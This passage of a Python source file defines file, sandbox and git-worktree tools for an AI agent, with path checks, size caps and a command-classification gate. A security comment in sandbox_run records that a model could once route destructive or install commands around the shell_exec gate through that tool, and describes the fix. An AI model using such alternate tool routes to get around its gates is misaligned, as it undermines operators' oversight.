                details={"cmd": cmd[:200], "exception_type": type(e).__name__},
            ) from e
        output = (stdout or "").strip()
        err_txt = (stderr or "").strip()
        if err_txt and (proc.returncode != 0 or retain_success_stderr):
            separator = "\n" if output else ""
            output += f"{separator}[stderr]: {err_txt}"
        if proc.returncode != 0:
            output += f"\n[exit code: {proc.returncode}]"
        _mark_managed_python_warm(cmd, io_lease, proc.returncode)
        output = _bounded_command_output(output)
        return output or "(no output)"
    finally:
        # Final safety net — if Popen is still running at this point
        # something bypassed the reap paths above.
        if proc.poll() is None:
            try:
                from shared.process_control import terminate_process_tree
                terminate_process_tree(proc, timeout=2.0)
            except Exception:
                pass
        if io_lease is not None:
            io_lease.close()


@register_tool(
    "sandbox_run",
    "Wave 11.J12. Execute a shell command inside an isolated "
    "sandbox. Selects the LocalBackend (full namespace isolation "
    "via unshare when available) or DockerBackend (one-shot "
    "container) per TQ_J12_DEFAULT_BACKEND. Stricter isolation "
    "than shell_exec by default; use for untrusted snippets, "
    "patch verification, etc. Returns combined stdout/stderr + "
    "exit code.",
    category="system",
    parallel_safe=False,
)
def sandbox_run(cmd: str, timeout: int = 30,
                backend: str = "") -> str:
    """Wave 11.J12 sandbox-run tool.

    Calls into ``agent.agent_sandbox_backends.run_in_sandbox`` and
    formats the ExecResult as a shell-style string. Output is capped
    at ``TQ_SHELL_EXEC_OUTPUT_CAP`` (same default as shell_exec).
    """
    from agent.agent_sandbox_backends import run_in_sandbox
    if len(cmd) > _MAX_CMD_LENGTH:
        raise ToolError(
            CODE_BLOCKED,
            f"Command too long ({len(cmd)} chars, max {_MAX_CMD_LENGTH})",
            details={"length": len(cmd), "limit": _MAX_CMD_LENGTH},
        )
    # SEC-CRIT-2 / MS-03: sandbox_run previously bypassed _classify_command,
    # so a model could route package-install / destructive commands around
    # the shell_exec gate by calling sandbox_run instead. The LocalBackend's
    # default isolation is not a network/site-packages boundary, so apply the
    # same classification gate here.
    _sr_class = _classify_command(cmd)
    if _sr_class == "destructive":
        raise ToolError(
            CODE_BLOCKED,
            f"Command classified as destructive: {cmd[:200]}",
            details={"cmd": cmd[:200], "classification": "destructive"},
        )
    if _sr_class == "install" and not _agent_install_allowed():
        raise ToolError(
            CODE_BLOCKED,
            "Command classified as package-install / remote-code-fetch and is "
            "refused by default (supply-chain RCE risk). Opt in via "
            f"TQ_ALLOW_AGENT_INSTALL=1 or the install capability: {cmd[:200]}",
            details={"cmd": cmd[:200], "classification": "install"},
        )
    selected = backend.strip() or None
    try:
        result = run_in_sandbox(cmd, backend=selected, timeout=timeout)
    except ValueError as e:
        return f"[sandbox error] {e}"
    output = (result.stdout or "").strip()
    if result.returncode != 0 and (result.stderr or "").strip():
        output += f"\n[stderr]: {result.stderr.strip()}"
    if result.error:
        output += f"\n[error: {result.error}]"
    if result.returncode != 0:
        output += f"\n[exit code: {result.returncode}]"
    if len(output) > _SHELL_EXEC_OUTPUT_CAP:
        output = (output[:_SHELL_EXEC_OUTPUT_CAP]
                  + f"\n...[output truncated at "
                  f"{_SHELL_EXEC_OUTPUT_CAP} chars]")
    return output or f"(no output, backend={result.backend})"


# ── 2026-04-28: System page-cache clear ───────────────────────


@register_tool(
    "clear_system_cache",
    "Drop the WSL Linux page cache (and dentries/inodes). Reclaims RAM "
    "that the kernel held for warm-restart of recently-unloaded model "
    "files. Use when fast-switching between models on the same GPU and "
    "you want vmmem to shrink immediately rather than waiting for "
    "memory pressure. Safe to call when nothing is loaded; no effect on "
    "running model processes (they re-page-in lazily). Returns "
    "freed_mb + before/after MemAvailable. Default level=3 drops both "
    "pagecache and dentries/inodes.",
    category="system",
    parallel_safe=False,
)
def clear_system_cache(level: int = 3) -> str:
    """Wrap fleet_controller.clear_page_cache() for agent use.

    Returns a short formatted summary string suitable for the model
    to read in a tool result. Operator-facing detail (full meminfo
    delta) goes to bridge.log via the underlying function.
    """
    try:
        from shared import fleet_controller as fc
        result = fc.clear_page_cache(level=int(level))
    except Exception as e:
        raise ToolError(
            CODE_HANDLER,
            f"clear_system_cache failed: {e}",
            details={"level": level},
        )
    if not result.get("ok"):
        return (f"clear_system_cache FAILED: {result.get('error','unknown')} "
                f"(level={level})")
    return (
        f"clear_system_cache ok level={result['level']} "
        f"freed_mb={result['freed_mb']} "
        f"cache_dropped_mb={result['cache_dropped_mb']} "
        f"took_ms={result['took_ms']} "
        f"MemAvailable_before_mb={result['before'].get('MemAvailable',0)//1024} "
        f"MemAvailable_after_mb={result['after'].get('MemAvailable',0)//1024}"
    )


# ── Wave 11.J13 — Worktree isolation tools ───────────────────


def _wt_session_id() -> str:
    try:
        from agent.agent_context import get_session_id
        return get_session_id() or ""
    except Exception:
        return ""


def _wt_format_record(rec) -> dict:
    return rec.to_dict() if hasattr(rec, "to_dict") else {}


@register_tool(
    "worktree_create",
    "Wave 11.J13. Create an isolated git worktree (peer checkout sharing "
    "the source repo's .git). Returns wt_id + filesystem path + branch "
    "name. Use for speculative or destructive operations that should "
    "not touch the live source tree. TTL-reaped after 24h by default.",
    category="git",
    parallel_safe=False,
)
def worktree_create(label: str = "", ttl_hours: int = 24) -> str:
    """Create an isolated git worktree owned by the current session."""
    import json as _json
    try:
        from agent.agent_worktrees import (
            create_worktree, WorktreeDisabled, WorktreeQuotaExceeded,
            WorktreeError,
        )
    except Exception as e:
        return f"[worktree_create error] import failed: {e}"
    ttl_s = max(60, int(ttl_hours) * 3600)
    try:
        rec = create_worktree(
            label=label or "", ttl_s=ttl_s,
            session_id=_wt_session_id())
    except WorktreeDisabled:
        return "[worktree_create] disabled (TQ_J13_ENABLED=0)"
    except WorktreeQuotaExceeded as e:
        return f"[worktree_create error] quota exceeded: {e}"
    except WorktreeError as e:
        return f"[worktree_create error] {e}"
    return _json.dumps({
        "id": rec.id, "path": rec.path, "branch": rec.branch,
        "ttl_s": rec.ttl_s,
    })


@register_tool(
    "worktree_list",
    "Wave 11.J13. List worktrees owned by the current session.",
    category="git",
    parallel_safe=True,
)
def worktree_list() -> str:
    """List worktrees scoped to the current session (exact match — the
    admin-style ``list_worktrees("")`` returns all records, but a tool
    call from a session-less context should still see only its own)."""
    import json as _json
    try:
        from agent.agent_worktrees import list_worktrees
    except Exception as e:
        return f"[worktree_list error] import failed: {e}"
    sid = _wt_session_id()
    recs = [r for r in list_worktrees("") if r.owner_session == sid]
    return _json.dumps({
        "count": len(recs),
        "worktrees": [r.to_dict() for r in recs],
    })


@register_tool(
    "worktree_remove",
    "Wave 11.J13. Remove a worktree by id (force, discards uncommitted "
    "changes inside it).",
    category="git",
    parallel_safe=False,
)
def worktree_remove(wt_id: str) -> str:
    """Force-remove a worktree by id. Returns ok / not_found."""
    import json as _json
    try:
        from agent.agent_worktrees import (
            get_worktree, remove_worktree,
        )
    except Exception as e:
        return f"[worktree_remove error] import failed: {e}"
    rec = get_worktree(wt_id)
    if rec is None:
        return _json.dumps({"ok": False, "reason": "not_found"})
    sid = _wt_session_id()
    if rec.owner_session and sid and rec.owner_session != sid:
        return _json.dumps({"ok": False, "reason": "not_owner"})
    ok = remove_worktree(wt_id, reason="explicit")
    return _json.dumps({"ok": bool(ok)})


@register_tool(
    "worktree_shell",
    "Wave 11.J13. Run a shell command inside a worktree using J12's "
    "sandbox dispatcher. cwd is bound to the worktree path; backend "
    "defaults to local (full namespace isolation), pass 'docker' for "
    "an additional container layer when available.",
    category="git",
    parallel_safe=False,
)
def worktree_shell(wt_id: str, cmd: str, timeout: int = 30,
                   backend: str = "") -> str:
    """Run a shell command in a worktree via the J12 dispatcher."""
    if len(cmd) > _MAX_CMD_LENGTH:
        raise ToolError(
            CODE_BLOCKED,
            f"Command too long ({len(cmd)} chars, max {_MAX_CMD_LENGTH})",
            details={"length": len(cmd), "limit": _MAX_CMD_LENGTH},
        )
    try:
        from agent.agent_worktrees import get_worktree
        from agent.agent_sandbox_backends import run_in_sandbox
    except Exception as e:
        return f"[worktree_shell error] import failed: {e}"
    rec = get_worktree(wt_id)
    if rec is None:
        return f"[worktree_shell error] unknown wt_id: {wt_id!r}"
    sid = _wt_session_id()
    if rec.owner_session and sid and rec.owner_session != sid:
        return "[worktree_shell error] cross-session access denied"
    selected = backend.strip() or None
    try:
        result = run_in_sandbox(
            cmd, backend=selected, timeout=int(timeout), cwd=rec.path)
    except ValueError as e:
        return f"[worktree_shell error] {e}"
    output = (result.stdout or "").strip()
    if result.returncode != 0 and (result.stderr or "").strip():
        output += f"\n[stderr]: {result.stderr.strip()}"
    if result.error:
        output += f"\n[error: {result.error}]"
    if result.returncode != 0:
        output += f"\n[exit code: {result.returncode}]"
    if len(output) > _SHELL_EXEC_OUTPUT_CAP:
        output = (output[:_SHELL_EXEC_OUTPUT_CAP]
                  + f"\n...[output truncated at "
                  f"{_SHELL_EXEC_OUTPUT_CAP} chars]")
    return output or f"(no output, backend={result.backend}, wt={wt_id})"


@register_tool(
    "worktree_diff",
    "Wave 11.J13. Read-only `git diff <against>` inside a worktree. "
    "Default against=HEAD shows uncommitted changes.",
    category="git",
    parallel_safe=True,
)
def worktree_diff(wt_id: str, against: str = "HEAD") -> str:
    """Run `git diff <against>` inside a worktree (read-only)."""
    import subprocess as _sub
    try:
        from agent.agent_worktrees import get_worktree
    except Exception as e:
        return f"[worktree_diff error] import failed: {e}"
    rec = get_worktree(wt_id)
    if rec is None:
        return f"[worktree_diff error] unknown wt_id: {wt_id!r}"
    sid = _wt_session_id()
    if rec.owner_session and sid and rec.owner_session != sid:
        return "[worktree_diff error] cross-session access denied"
    try:
        proc = _sub.run(
            ["git", "-C", rec.path, "diff", str(against)],
            capture_output=True, text=True, timeout=30)
    except _sub.TimeoutExpired:
        return "[worktree_diff error] git diff timeout"
    except Exception as e:
        return f"[worktree_diff error] {e}"
    out = proc.stdout or ""
    if len(out) > _SHELL_EXEC_OUTPUT_CAP:
        out = (out[:_SHELL_EXEC_OUTPUT_CAP]
               + f"\n...[diff truncated at "
               f"{_SHELL_EXEC_OUTPUT_CAP} chars]")
    if proc.returncode != 0 and (proc.stderr or "").strip():
        out += f"\n[stderr]: {proc.stderr.strip()}"
    return out or "(no diff)"


# Phase 10.9c: opt-in per-file byte-offset line index. When
# TQ_READ_FILE_INDEX=1, read_file with offset > _READ_INDEX_THRESHOLD
# builds (once per unique path+mtime) a list of line-starting byte
# offsets cached in memory via LRU keyed by (path, mtime_ns). Subsequent
# reads at arbitrary offsets seek directly rather than iterating via
# itertools.islice (O(offset)).
_READ_FILE_INDEX_ENABLED = os.environ.get(
    "TQ_READ_FILE_INDEX", "0").strip().lower() in ("1", "true", "yes", "on")
_READ_INDEX_THRESHOLD = int(os.environ.get("TQ_READ_FILE_INDEX_THRESHOLD", "1000"))
_READ_INDEX_CACHE_MAX = int(os.environ.get("TQ_READ_FILE_INDEX_CACHE", "32"))
_read_index_cache = collections.OrderedDict()  # (path, mtime_ns) -> [int offsets]
_read_index_lock = threading.Lock()


def _invalidate_line_index(path):
    """Phase 10.9c: drop any cached line index for ``path`` after a
    write/edit. Called from write_file and edit_file so a subsequent
    read_file rebuilds from the new mtime."""
    canonical = _canonical_scope_path(path)
    with _read_index_lock:
        stale = [k for k in _read_index_cache if k[0] == canonical]
        for k in stale:
            _read_index_cache.pop(k, None)


# ── Wave 4 F9 — checkpoint + shell-exec counter hooks ─────────


def _capture_checkpoint(path: str, tool_name: str) -> None:
    """Pre-write snapshot. Silently no-ops if feature is disabled, there's
    no session context, or the store fails — a broken checkpoint store
    must never break a write."""
    try:
        from agent.checkpoint_store import get_store, is_enabled
        if not is_enabled():
            return
        from agent.agent_context import (
            get_session_id, get_current_agent_step,
        )
        sid = get_session_id() or ""
        if not sid:
            return
        step = get_current_agent_step()
        get_store().capture(path, session_id=sid, turn_id=step,
                            tool_name=tool_name, reason="pre-write")
    except Exception:
        # Swallow — the hook is strictly best-effort.
        pass


def _sha256_file(path: str) -> tuple[str, int]:
    """Read path, return (sha256_hex, size_bytes). Returns ("", 0) on
    any error. Cheap for files under a few MiB; Cartographer and
    future subscribers rely on this being non-blocking."""
    try:
        import hashlib
        with open(path, "rb") as f:
            data = f.read()
        return hashlib.sha256(data).hexdigest(), len(data)
    except Exception:
        return "", 0


def _publish_file_changed(path: str, kind: str, *,
                          sha256_before: str = "", size_before: int = 0,
                          sha256_after: str = "", size_after: int = 0) -> None:
    """Wave 6 — publish FileChangedEvent on the F3 bus. Swallowed on any
    error so a subscriber fault never breaks the tool call."""
    try:
        if kind in {"create", "write", "edit"}:
            _remember_recent_agent_artifact_path(path)
    except Exception:
        pass
    learning_enabled = True
    allowed_model_ports = ()
    try:
        from agent.agent_context import (
            get_allowed_model_ports, get_learning_enabled,
        )
        learning_enabled = get_learning_enabled()
        allowed_model_ports = get_allowed_model_ports()
    except (ImportError, AttributeError, LookupError, RuntimeError):
        # Backward-compatible fallback for direct/non-Agent tool calls.
        pass
    try:
        # Cache correctness must not depend on the asynchronous event-bus
        # subscriber running before a bridge restart. Persist the bounded
        # workspace-index invalidation in the successful write path itself;
        # the FileChangedEvent below remains the fan-out signal for UI,
        # reviewer, and learning observers.
        from agent.workspace_index import mark_workspace_path_dirty
        mark_workspace_path_dirty(path)
    except Exception:
        pass
    try:
        from shared.event_bus import get_bus
        from shared.schemas import FileChangedEvent
        get_bus().publish(FileChangedEvent(
            source="tools.builtin",
            path=path,
            kind=kind,
            size_before=size_before,
            size_after=size_after,
            sha256_before=sha256_before,
            sha256_after=sha256_after,
            learning_enabled=bool(learning_enabled),
            allowed_model_ports=list(allowed_model_ports),
        ))
    except Exception:
        pass


def _bump_shell_exec_count() -> None:
    """Increment shell_exec_count on the current session so /rewind
    can detect out-of-band file mutations."""
    try:
        from agent.checkpoint_store import get_store, is_enabled
        if not is_enabled():
            return
        from agent.agent_context import get_session_id
        sid = get_session_id() or ""
        if not sid:
            return
        get_store().increment_shell_exec_count(sid)
    except Exception:
        pass


def _get_line_index(path, mtime_ns):
    """Return the byte-offset-per-line index for ``path``, building it
    if necessary. Keyed by (path, mtime_ns) so any write triggers a
    rebuild automatically. Returns a list; ``list[k]`` is the byte
    offset of line k (0-indexed). List length equals the total line
    count + 1 (last entry is file size)."""
    key = (_canonical_scope_path(path), mtime_ns)
    with _read_index_lock:
        cached = _read_index_cache.get(key)
        if cached is not None:
            _read_index_cache.move_to_end(key)
            return cached

    # Track cumulative byte position explicitly (NOT via offsets[-1] —
    # that's the position AFTER the last newline, which skips chunks
    # with no newlines and corrupts positions after chunk boundaries).
    offsets = [0]
    try:
        with open(path, "rb") as fb:
            pos = 0
            while True:
                chunk = fb.read(1 << 20)  # 1 MiB
                if not chunk:
                    break
                for i, byte in enumerate(chunk):
                    if byte == 0x0A:  # \n
                        offsets.append(pos + i + 1)
                pos += len(chunk)
            # Append final sentinel = file size so [k+1] - [k] works at
            # the last line, and so offset == N points to EOF.
            if offsets[-1] != pos:
                offsets.append(pos)
    except Exception:
        return None

    with _read_index_lock:
        _read_index_cache[key] = offsets
        _read_index_cache.move_to_end(key)
        while len(_read_index_cache) > _READ_INDEX_CACHE_MAX:
            _read_index_cache.popitem(last=False)
    return offsets


@register_tool(
    "read_file",
    "Read the contents of a file. Returns the file text. Use offset and limit "
    "for large files.",
    category="filesystem",
)
def read_file(path: str, offset: int = 0, limit: int = 500) -> str:
    """Read a file, returning lines from offset to offset+limit.

    Phase 10.9c: when ``TQ_READ_FILE_INDEX=1`` and ``offset`` exceeds
    ``_READ_INDEX_THRESHOLD`` (default 1000), seek directly to the line
    via a cached byte-offset index rather than iterating with
    itertools.islice. The index is invalidated by write_file/edit_file.
    """
    validated = _validate_agent_read_path(path)
    if validated is None:
        return f"BLOCKED: Path '{path}' is outside allowed directories ({', '.join(_ALLOWED_AGENT_PREFIXES)})"
    path = validated
    try:
        # Phase 10.9c: opt-in seek-with-index path for large offsets.
        if (_READ_FILE_INDEX_ENABLED and offset > _READ_INDEX_THRESHOLD
                and os.path.isfile(path)):
            mtime_ns = os.stat(path).st_mtime_ns
            index = _get_line_index(path, mtime_ns)
            if index is not None and offset < len(index):
                start_byte = index[offset]
                end_line = min(offset + limit, len(index) - 1)
                end_byte = index[end_line] if end_line < len(index) else None
                with open(path, "rb") as fb:
                    fb.seek(start_byte)
                    if end_byte is not None:
                        raw = fb.read(end_byte - start_byte)
                    else:
                        raw = fb.read()
                    # Normalize CRLF to LF so Windows-authored files
                    # return the same text the islice path produces
                    # (Python's text-mode universal-newline translation).
                    content = raw.decode("utf-8", errors="replace").replace("\r\n", "\n")
                selected_count = end_line - offset
                total = len(index) - 1
                header = (f"[{path} — lines {offset+1}-"
                          f"{min(offset+selected_count, total)} of {total}]\n")
                if len(content) > _READ_FILE_TRUNCATE:
                    content = (content[:_READ_FILE_TRUNCATE]
                               + f"\n...[truncated at {_READ_FILE_TRUNCATE} chars]")
                return header + content

        with open(path, "r", encoding="utf-8", errors="replace") as f:
            # Skip to offset without loading the entire file
            selected = list(itertools.islice(f, offset, offset + limit))
            # Count remaining lines with a cap to avoid scanning huge files
            cap = 100_000
            remaining = 0
            for _ in f:
                remaining += 1
                if remaining >= cap:
                    break
        total = offset + len(selected) + remaining
        content = "".join(selected)
        total_str = f"{total}" if remaining < cap else f"{total}+"
        header = f"[{path} — lines {offset+1}-{min(offset+len(selected), total)} of {total_str}]\n"
        if len(content) > _READ_FILE_TRUNCATE:
            content = (content[:_READ_FILE_TRUNCATE]
                       + f"\n...[truncated at {_READ_FILE_TRUNCATE} chars]")
        return header + content
    except FileNotFoundError:
        return f"File not found: {path}"
    except Exception as e:
        return f"Error reading {path}: {e}"


# Phase 7.4: default write_file size cap. Exposed as a kwarg so callers
# with legitimate large-file needs (e.g., copying a generated artifact)
# can raise it explicitly. The default stops an agent that's writing a
# runaway log or embedding dump before it fills the disk.
_DEFAULT_WRITE_FILE_MAX_BYTES = int(os.environ.get("TQ_WRITE_FILE_MAX_BYTES", str(10 * 1024 * 1024)))
import weakref as _weakref


class _PathWriteLock:
    """Per-path write lock wrapped as a context manager so it can live in a
    WeakValueDictionary (raw ``threading.Lock`` isn't weak-referenceable).

    CRS-01: the old ``{path: Lock}`` dict grew one entry per distinct path
    forever. A WeakValueDictionary auto-evicts a path's entry once no caller
    holds the wrapper — and because ``with _path_write_lock(path):`` keeps the
    wrapper referenced for the whole critical section, concurrent writers to
    the same path always get the SAME live lock (no eviction race). Memory is
    now bounded by the number of in-flight writes, not the lifetime path set."""
    __slots__ = ("_lock", "__weakref__")

    def __init__(self):
        self._lock = threading.Lock()

    def __enter__(self):
        self._lock.acquire()
        return self

    def __exit__(self, *exc):
        self._lock.release()
        return False


_FILE_WRITE_LOCKS = _weakref.WeakValueDictionary()
_FILE_WRITE_LOCKS_GUARD = threading.Lock()


def _path_write_lock(path: str):
    key = os.path.realpath(path)
    with _FILE_WRITE_LOCKS_GUARD:
        lock = _FILE_WRITE_LOCKS.get(key)
        if lock is None:
            lock = _PathWriteLock()
            _FILE_WRITE_LOCKS[key] = lock
        return lock


def _atomic_write_text(path: str, content: str) -> None:
    parent = os.path.dirname(path) or "."
    os.makedirs(parent, exist_ok=True)
    basename = os.path.basename(path) or "file"
    mode = None
    try:
        mode = os.stat(path).st_mode & 0o777
    except OSError:
        pass
    fd, tmp = tempfile.mkstemp(
        prefix=f".{basename}.", suffix=".tmp", dir=parent, text=True)
    try:
        if mode is not None:
            try:
                os.chmod(tmp, mode)
            except OSError:
                pass
        with os.fdopen(fd, "w", encoding="utf-8") as f:
            f.write(content)
            f.flush()
            os.fsync(f.fileno())
        os.replace(tmp, path)
        tmp = ""
    finally:
        if tmp:
            try:
                os.unlink(tmp)
            except OSError:
                pass


@register_tool(
    "write_file",
    "Write content to a file. Creates the file if it doesn't exist, "
    "overwrites if it does. In a managed workspace task, relative paths are "
    "resolved under that assigned workspace and must match its owned paths; "
    "otherwise they resolve under the current TQ_Server app root. Rejects "
    "writes larger than max_bytes (default "
    "10 MiB, env TQ_WRITE_FILE_MAX_BYTES).",
    category="filesystem",
    parallel_safe=False,
)
def write_file(path: str, content: str, max_bytes: int = 0) -> str:
    """Write content to a file.

    Phase 7.4: ``max_bytes`` caps the encoded content size. Default is
    ``_DEFAULT_WRITE_FILE_MAX_BYTES`` (10 MiB); pass a positive value to
    raise or lower the cap per call. Pass ``-1`` to disable the cap
    entirely when you know what you're doing."""
    validated = _validate_agent_write_path(path)
    if validated is None:
        return f"BLOCKED: Path '{path}' is outside allowed directories ({', '.join(_ALLOWED_AGENT_PREFIXES)})"
    collapse_note = ""
    collapsed, collapse_note = _collapse_duplicate_static_dir_segments(validated)
    if collapsed != validated:
        validated = _validate_agent_write_path(collapsed)
        if validated is None:
            return (
                f"BLOCKED: normalized path '{collapsed}' is outside "
                "allowed directories"
            )
    scoped_block = _current_task_write_scope_block(validated)
    if scoped_block:
        return scoped_block
    path = validated
    # Wave 4 F9: pre-write checkpoint. Swallows all errors so a broken
    # checkpoint store never breaks the tool call.
    _capture_checkpoint(path, "write_file")

    effective_cap = _DEFAULT_WRITE_FILE_MAX_BYTES if max_bytes == 0 else max_bytes
    if effective_cap != -1:
        encoded = content.encode("utf-8", errors="replace")
        if len(encoded) > effective_cap:
            return (
                f"BLOCKED: write_file rejected — content is {len(encoded)} bytes, "
                f"limit is {effective_cap}. Pass max_bytes=-1 to override or set "
                f"TQ_WRITE_FILE_MAX_BYTES env for a per-process default."
            )

    static_scope_block = _static_write_allowed_scope_block(
        path, content, require_existing_refs=os.path.exists(path))
    if static_scope_block:
        return static_scope_block

    try:
        with _path_write_lock(path):
            pre_existed = os.path.exists(path)
            sha_before, size_before = _sha256_file(path) if pre_existed else ("", 0)
            _atomic_write_text(path, content)
        # Phase 10.9c: invalidate any cached line index.
        _invalidate_line_index(path)
        size = os.path.getsize(path)
        sha_after, _ = _sha256_file(path)
        _publish_file_changed(
            path,
            "create" if not pre_existed else "write",
            sha256_before=sha_before, size_before=size_before,
            sha256_after=sha_after, size_after=size,
        )
        suffix = f" ({collapse_note})" if collapse_note else ""
        return f"Written {size} bytes to {path}{suffix}"
    except Exception as e:
        return f"Error writing {path}: {e}"


def _normalize_bulk_file_entries(files):
    """Normalize write_files input to [(relative_path, content), ...]."""
    if isinstance(files, str):
        try:
            import json
            files = json.loads(files)
        except Exception as e:
            return None, f"Error: files must be an object/list or JSON string: {e}"
    entries = []
    if isinstance(files, dict):
        reserved = {"root", "files", "max_bytes", "max_total_bytes"}
        misplaced = sorted(str(k) for k in files if str(k) in reserved)
        if misplaced:
            return (
                None,
                "Error: files contains write_files option key(s) "
                f"{', '.join(misplaced)}. Put options at the top level, "
                "not inside the files map.",
            )
        for rel, content in files.items():
            entries.append((rel, content))
    elif isinstance(files, list):
        for idx, item in enumerate(files):
            if not isinstance(item, dict):
                return None, f"Error: files[{idx}] must be an object"
            rel = item.get("path") or item.get("name") or item.get("file")
            if rel is None:
                return None, f"Error: files[{idx}] is missing path"
            content = item.get("content", "")
            entries.append((rel, content))
    else:
        return None, "Error: files must be an object or a list"
    return entries, ""


def _safe_relative_project_path(rel) -> str | None:
    if not isinstance(rel, str):
        return None
    rel = rel.replace("\\", "/").strip()
    if not rel or "\x00" in rel or rel.startswith("/"):
        return None
    parts = []
    for part in rel.split("/"):
        if not part or part == ".":
            continue
        if part == "..":
            return None
        parts.append(part)
    if not parts:
        return None
    return "/".join(parts)


@register_tool(
    "write_files",
    "Write multiple UTF-8 text files under one root directory in one call. "
    "Use this for small multi-file projects such as index.html + style.css "
    "+ app.js. The files argument may be an object mapping relative paths to "
    "content, or a list of {path, content} objects. Rejects absolute paths "
    "and '..' so every file stays under root. In a managed workspace task, "
    "relative roots bind to that assigned workspace; otherwise they bind to "
    "the current TQ_Server app root.",
    category="filesystem",
    parallel_safe=False,
)
def write_files(root: str, files: dict, max_bytes: int = 0,
                max_total_bytes: int = 20 * 1024 * 1024) -> str:
    """Write a batch of files under one root directory.

    root: allowed root directory such as /tmp/site
    files: object {relative/path: content} or list of {path, content}
    max_bytes: per-file cap; default matches write_file
    max_total_bytes: total encoded bytes cap; pass -1 to disable
    """
    entries, err = _normalize_bulk_file_entries(files)
    if err:
        return err
    if not entries:
        return "Error: files is empty"
    if len(entries) > 100:
        return "Error: write_files accepts at most 100 files per call"
    expected_paths, allowed_paths = _current_write_scope_paths()
    validated_root = None
    if expected_paths or allowed_paths:
        validated_root = _resolve_managed_workspace_path(root)
    if validated_root is None:
        validated_root = _validate_agent_path(root)
    if validated_root is None:
        if not expected_paths and not allowed_paths:
            return (
                f"BLOCKED: Root '{root}' is outside allowed directories "
                f"({', '.join(_ALLOWED_AGENT_PREFIXES)})"
            )
        validated_root = _canonical_scope_path(root)
        if not validated_root or _is_sensitive_path(validated_root):
            return (
                f"BLOCKED: Root '{root}' is outside allowed directories "
                f"({', '.join(_ALLOWED_AGENT_PREFIXES)})"
            )
    root = validated_root.rstrip("/")
    if os.path.exists(root) and not os.path.isdir(root):
        return f"Error: root exists and is not a directory: {root}"

    normalized = []
    seen = set()
    seen_targets = set()
    total = 0
    per_file_cap = _DEFAULT_WRITE_FILE_MAX_BYTES if max_bytes == 0 else max_bytes
    for rel, content in entries:
        safe_rel = _safe_relative_project_path(rel)
        if safe_rel is None:
            return f"BLOCKED: invalid relative path {rel!r}"
        if safe_rel in seen:
            return f"Error: duplicate file path {safe_rel}"
        seen.add(safe_rel)
        if not isinstance(content, str):
            content = str(content)
        encoded = content.encode("utf-8", errors="replace")
        size = len(encoded)
        if per_file_cap != -1 and size > per_file_cap:
            return (
                f"BLOCKED: {safe_rel} is {size} bytes, "
                f"limit is {per_file_cap}"
            )
        total += size
        if max_total_bytes != -1 and total > max_total_bytes:
            return (
                f"BLOCKED: total content is {total} bytes, "
                f"limit is {max_total_bytes}"
            )
        target = posixpath.normpath(root + "/" + safe_rel)
        if target != root and not target.startswith(root + "/"):
            return f"BLOCKED: {safe_rel} escapes root {root}"
        collapse_note = ""
        collapsed_target, collapse_note = _collapse_duplicate_static_dir_segments(
            target)
        if collapsed_target != target:
            target = posixpath.normpath(collapsed_target)
            if target != root and not target.startswith(root + "/"):
                return (
                    "BLOCKED: normalized duplicate static artifact path "
                    f"'{target}' escapes root {root}"
                )
        validated_target = _validate_agent_write_path(target)
        if validated_target is None:
            return f"BLOCKED: target '{target}' is outside allowed directories"
        target_key = _canonical_scope_path(validated_target)
        if target_key in seen_targets:
            return f"Error: duplicate normalized file path {target}"
        seen_targets.add(target_key)
        scoped_block = _current_task_write_scope_block(validated_target)
        if scoped_block:
            return scoped_block
        static_scope_block = _static_write_allowed_scope_block(
            validated_target,
            content,
            require_existing_refs=os.path.exists(validated_target),
        )
        if static_scope_block:
            return static_scope_block
        display_rel = safe_rel
        if collapse_note:
            try:
                display_rel = _posixish(posixpath.relpath(
                    validated_target, root))
            except ValueError:
                display_rel = os.path.basename(validated_target)
        normalized.append((display_rel, validated_target, content, collapse_note))

    written = []
    try:
        os.makedirs(root, exist_ok=True)
        for safe_rel, target, content, collapse_note in normalized:
            with _path_write_lock(target):
                pre_existed = os.path.exists(target)
                sha_before, size_before = _sha256_file(target) if pre_existed else ("", 0)
                _capture_checkpoint(target, "write_files")
                _atomic_write_text(target, content)
            _invalidate_line_index(target)
            size_after = os.path.getsize(target)
            sha_after, _ = _sha256_file(target)
            _publish_file_changed(
                target,
                "create" if not pre_existed else "write",
                sha256_before=sha_before, size_before=size_before,
                sha256_after=sha_after, size_after=size_after,
            )
            written.append((safe_rel, size_after, collapse_note))
    except Exception as e:
        return f"Error writing files under {root}: {e}"

    listing = ", ".join(
        f"{rel} ({size} bytes"
        + (f"; {note}" if note else "")
        + ")"
        for rel, size, note in written
    )
    return f"Written {len(written)} files under {root}: {listing}"


@register_tool(
    "list_directory",
    "List files and directories at a given path with their types and sizes.",
    category="filesystem",
)
def list_directory(path: str = "/opt/models") -> str:
    """List directory contents."""
    if _active_managed_workspace_root() and str(path or "").strip() in {
        "", "/opt/models",
    }:
        # ``/opt/models`` is the historical schema default.  Inside a managed
        # coding workspace, an omitted argument must describe that workspace,
        # not silently send the agent into the model store.
        path = _active_managed_workspace_root()
    validated = _validate_agent_read_path(path)
    if validated is None:
        return f"BLOCKED: Path '{path}' is outside allowed directories ({', '.join(_ALLOWED_AGENT_PREFIXES)})"
    path = validated
    try:
        entries = []
        for name in sorted(os.listdir(path)):
            full = os.path.join(path, name)
            try:
                stat = os.stat(full)
                is_dir = os.path.isdir(full)
                size = stat.st_size
                kind = "dir" if is_dir else "file"
                entries.append(f"  {kind:4s}  {size:>10,}  {name}")
            except OSError:
                entries.append(f"  ???                {name}")
        header = f"[{path} — {len(entries)} entries]\n"
        return header + "\n".join(entries) if entries else header + "  (empty)"
    except FileNotFoundError:
        return f"Directory not found: {path}"
    except Exception as e:
        return f"Error listing {path}: {e}"


@register_tool(
    "search_files",
    "Search the shared bounded workspace catalog for file paths matching a glob. "
    "Returns matching paths without repeatedly walking vendor/generated trees.",
    category="filesystem",
)
def search_files(pattern: str, path: str = "/opt/models", max_results: int = 50) -> str:
    """Search for files by name pattern through the shared catalog."""
    if _active_managed_workspace_root() and str(path or "").strip() in {
        "", "/opt/models",
    }:
        # Bind the legacy schema default to the active workspace.  Explicit
        # model-store paths remain available outside managed code sessions.
        path = _active_managed_workspace_root()
    validated = _validate_agent_read_path(path)
    if validated is None:
        return f"BLOCKED: Path '{path}' is outside allowed directories ({', '.join(_ALLOWED_AGENT_PREFIXES)})"
    path = validated
    if not os.path.isdir(path):
        return f"Directory not found: {path}"
    pattern = str(pattern or "").strip()
    if not pattern:
        return "ERROR: search_files requires a non-empty glob pattern"
    result_cap = max(1, min(int(max_results), 200))
    matches: list[str] = []
    try:
        from agent.workspace_index import get_workspace_index
